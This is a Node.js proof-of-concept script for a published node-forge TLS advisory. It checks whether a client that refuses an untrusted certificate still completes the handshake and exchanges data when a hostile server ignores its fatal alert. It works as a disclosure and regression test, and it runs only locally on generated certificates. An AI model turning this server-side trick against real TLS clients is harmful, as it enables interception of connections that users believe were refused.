// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-7v6x-962f-pq9p
//
// Stephan Lipp (@sphl, Ada Logics), found with Anthropic's Claude
//
// Regression tests: tests/unit/tls.js ("fatal alerts").
//
// Run: node tests/pocs/ghsa-7v6x-962f-pq9p.js .

// usage: node test.js <path to node-forge package>
// The parent process is the TLS server, each case runs the client in a child
// process. Carrier: blocking request/reply (4-byte length + bytes) on a pipe.
// Keys and certificates are made at start-up and are ordinary ones.
'use strict';
const fs = require('fs'), path = require('path'), crypto = require('crypto');
const {spawn} = require('child_process');
const forge = require(path.resolve(process.argv[2]));
const tls = forge.tls, pki = forge.pki;
const HOST = 'example.com', C_MSG = 'client-test-string', S_MSG = 'server-test-string';
const frame = s => {
  const b = Buffer.from(s, 'binary'), h = Buffer.alloc(4);
  h.writeUInt32BE(b.length);
  return Buffer.concat([h, b]);
};

function client(wiring, caPem) {
  const ev = [];
  const readN = n => {
    const b = Buffer.alloc(n);
    for(let o = 0; o < n;) {
      const r = fs.readSync(3, b, o, n - o, null);
      if(r === 0) throw new Error('carrier closed');
      o += r;
    }
    return b;
  };
  const exchange = out => {
    fs.writeSync(3, frame(out));
    return readN(readN(4).readUInt32BE()).toString('binary');
  };
  const inbox = [];
  const c = tls.createConnection({
    server: false, caStore: [caPem], virtualHost: HOST,
    // verify callback of the README client example
    verify(conn, verified, depth, certs) {
      if(depth === 0 && certs[0].subject.getField('CN').value !== HOST) {
        verified = {alert: tls.Alert.Description.bad_certificate, message: 'CN mismatch'};
      }
      ev.push(verified === true ? 'verify:ok' : 'verify:refused');
      return verified;
    },
    connected(conn) {
      ev.push('connected:' + conn.peerCertificate.issuer.getField('CN').value);
      conn.prepare(C_MSG);
    },
    tlsDataReady(conn) {
      const out = conn.tlsData.getBytes();
      if(!out) return;
      const reply = exchange(out);
      if(!reply) return;
      if(wiring === 'nested') conn.process(reply); else inbox.push(reply);
    },
    dataReady(conn) { ev.push('data:' + conn.data.getBytes()); },
    closed() { ev.push('closed'); },
    error(conn, e) { ev.push('error:' + e.origin); }
  });
  c.handshake();
  while(inbox.length) c.process(inbox.shift());
  console.log(JSON.stringify(ev));
}

function makeCert(cn, issuer) {
  const k = crypto.generateKeyPairSync('rsa', {modulusLength: 2048});
  const key = pki.privateKeyFromPem(k.privateKey.export({type: 'pkcs1', format: 'pem'}));
  const cert = pki.createCertificate();
  cert.publicKey = pki.setRsaPublicKey(key.n, key.e);
  cert.serialNumber = '01' + crypto.randomBytes(7).toString('hex');
  cert.validity.notBefore = new Date(Date.now() - 864e5);
  cert.validity.notAfter = new Date(Date.now() + 864e5);
  cert.setSubject([{name: 'commonName', value: cn}]);
  cert.setIssuer(issuer ? issuer.cert.subject.attributes : cert.subject.attributes);
  cert.setExtensions([{name: 'basicConstraints', cA: !issuer}]);
  cert.sign(issuer ? issuer.key : key, forge.md.sha256.create());
  return {cert, key, pem: pki.certificateToPem(cert), keyPem: pki.privateKeyToPem(key)};
}

function records(s) {
  const out = [];
  for(let i = 0; i + 5 <= s.length;) {
    const n = 5 + s.charCodeAt(i + 3) * 256 + s.charCodeAt(i + 4);
    out.push(s.substr(i, n));
    i += n;
  }
  return out;
}
const isFatalAlert = r => r.charCodeAt(0) === 21 && r.length === 7 && r.charCodeAt(5) === 2;
const isHelloDone = r => r.charCodeAt(0) === 22 && r.length === 9 && r.charCodeAt(5) === 14;

// persistent: the server keeps ServerHelloDone back, ignores the client's
// fatal alert and sends ServerHelloDone as the reply to it
function run(id, wiring, persistent, caPem) {
  return new Promise(resolve => {
    const res = {alert: false, serverGot: ''};
    let out = '', held = '', buf = Buffer.alloc(0), log = '';
    const s = tls.createConnection({
      server: true, getCertificate: () => id.pem, getPrivateKey: () => id.keyPem,
      connected() {}, closed() {}, error() {},
      tlsDataReady(conn) { out += conn.tlsData.getBytes(); },
      dataReady(conn) { res.serverGot += conn.data.getBytes(); conn.prepare(S_MSG); }
    });
    const p = spawn(process.execPath, [__filename, process.argv[2], 'client', wiring, caPem],
      {stdio: ['ignore', 'pipe', 'inherit', 'pipe'], timeout: 30000});
    p.stdout.on('data', d => log += d);
    p.stdio[3].on('error', () => {});
    p.stdio[3].on('data', d => {
      buf = Buffer.concat([buf, d]);
      while(buf.length >= 4 && buf.length >= 4 + buf.readUInt32BE()) {
        const n = buf.readUInt32BE(), req = buf.toString('binary', 4, 4 + n);
        buf = buf.subarray(4 + n);
        for(const r of records(req)) {
          if(isFatalAlert(r)) {
            res.alert = true;
            if(persistent) { out += held; held = ''; continue; }
          }
          s.process(r);
        }
        let reply = records(out);
        out = '';
        if(persistent && !res.alert) {
          held += reply.filter(isHelloDone).join('');
          reply = reply.filter(r => !isHelloDone(r));
        }
        p.stdio[3].write(frame(reply.join('')));
      }
    });
    p.on('close', code => {
      try { res.ev = code === 0 ? JSON.parse(log) : null; } catch(e) { res.ev = null; }
      resolve(res);
    });
  });
}

const has = (r, x) => r.ev.some(e => e.startsWith(x));
const bothWays = r => r.serverGot === C_MSG && r.ev.includes('data:' + S_MSG);
const completes = r => r.ev && r.ev.includes('connected:Test CA') && bothWays(r) &&
  !has(r, 'verify:refused') && !has(r, 'error') && !r.alert;
const refused = r => r.ev && r.alert && has(r, 'verify:refused') && has(r, 'error:client') &&
  !has(r, 'connected') && !has(r, 'data') && r.serverGot === '';
const accepted = r => r.ev && r.alert && r.ev[0] === 'verify:refused' &&
  r.ev.includes('connected:' + HOST) && bothWays(r);

async function main() {
  const ca = makeCert('Test CA'), good = makeCert(HOST, ca), bad = makeCert(HOST);
  console.log('node-forge ' + require(path.resolve(process.argv[2], 'package.json')).version);
  const cases = [
    ['control 1: trusted server, process() inside tlsDataReady', good, 'nested', false, completes],
    ['control 2: trusted server, process() from outer loop', good, 'loop', false, completes],
    ['control 3: untrusted server that honours the alert, inside', bad, 'nested', false, refused],
    ['control 4: untrusted server that ignores the alert, outer loop', bad, 'loop', true, refused],
    ['test: untrusted server that ignores the alert, inside', bad, 'nested', true, null]];
  let ok = true, last;
  for(const [name, id, wiring, persistent, want] of cases) {
    last = await run(id, wiring, persistent, ca.pem);
    console.log(name + '\n  client: ' + (last.ev ? last.ev.join(' ') : 'DID NOT RUN') +
      '\n  server: fatal alert seen=' + last.alert + ' read=' + JSON.stringify(last.serverGot));
    if(want && !want(last)) { ok = false; console.log('  control misbehaved'); }
  }
  console.log(!ok ? 'INCONCLUSIVE' : accepted(last) ? 'VULNERABLE' :
    refused(last) ? 'NOT VULNERABLE' : 'INCONCLUSIVE');
}

if(process.argv[3] === 'client') client(process.argv[4], process.argv[5]);
else main().catch(e => { console.log(e); console.log('INCONCLUSIVE'); });
